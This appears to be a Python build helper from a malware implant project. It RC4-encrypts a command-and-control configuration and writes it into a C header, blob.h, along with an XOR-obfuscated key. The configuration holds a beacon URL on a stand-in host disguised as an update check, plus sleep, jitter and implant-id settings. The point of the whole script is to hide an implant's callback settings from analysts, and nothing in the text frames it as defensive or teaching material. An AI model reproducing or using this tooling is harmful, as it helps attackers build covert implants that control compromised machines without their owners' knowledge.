"""Build-time helper: writes blob.h (RC4-encrypted config + XOR-obfuscated key)."""
import sys

KEY = b"k3y_m4t3rial!"
CONFIG = b"c2=https://update-check.invalid/api/v2/beacon;sleep=300;jitter=20;id=OPAL-7731"


def rc4(key, data):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) & 0xff
        S[i], S[j] = S[j], S[i]
    out, i, j = bytearray(), 0, 0
    for b in data:
        i = (i + 1) & 0xff
        j = (j + S[i]) & 0xff
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) & 0xff])
    return bytes(out)


def arr(name, data):
    return f"static const uint8_t {name}[{len(data)}] = {{{','.join(f'0x{b:02x}' for b in data)}}};\n"


with open(sys.argv[1], "w") as f:
    f.write(arr("kobf", bytes(b ^ 0x21 for b in KEY)))
    f.write(arr("blob", rc4(KEY, CONFIG)))
